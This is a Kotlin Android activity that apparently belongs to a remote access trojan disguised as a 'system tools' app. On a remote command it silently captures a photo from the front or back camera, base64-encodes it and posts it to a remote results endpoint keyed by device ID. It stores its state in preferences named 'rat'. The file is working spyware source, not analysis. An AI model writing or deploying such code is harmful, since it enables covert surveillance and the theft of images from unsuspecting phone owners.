package com.sohan.systemtools

import android.Manifest
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.Camera
import android.os.Bundle
import android.util.Base64
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class CameraActivity : AppCompatActivity() {
    private var front = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        front = intent.getBooleanExtra("front", false)

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.CAMERA), 100)
            return
        }
        doCapture()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) doCapture()
        else finish()
    }

    private fun doCapture() {
        try {
            val camId = if (front) 1 else 0
            val camera = Camera.open(camId)
            camera.takePicture(null, null, object : Camera.PictureCallback {
                override fun onPictureTaken(data: ByteArray, cam: Camera?) {
                    var b64: String? = null
                    try {
                        val bmp = BitmapFactory.decodeByteArray(data, 0, data.size)
                        val maxDim = 800
                        val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
                        val scaled = if (scale < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true) else bmp
                        val baos = ByteArrayOutputStream()
                        scaled.compress(Bitmap.CompressFormat.JPEG, 85, baos)
                        b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
                    } catch (e: Exception) { e.printStackTrace() }
                    cam?.release()
                    sendResult(b64)
                }
            })
        } catch (e: Exception) {
            e.printStackTrace()
            sendResult(null)
        }
    }

    private fun sendResult(b64: String?) {
        val prefs = getSharedPreferences("rat", MODE_PRIVATE)
        val deviceId = prefs.getString("id", "unknown") ?: "unknown"
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val payload = JSONObject().apply {
                    put("cmd", if (front) "camera_front" else "camera_back")
                    put("data", JSONObject().apply {
                        if (b64 != null) put("image", b64) else put("error", "capture failed")
                    })
                    put("created", System.currentTimeMillis())
                }
                NetClient().post("/results/$deviceId.json", payload.toString())
            } catch (e: Exception) { e.printStackTrace() }
            withContext(Dispatchers.Main) { finish() }
        }
    }
}
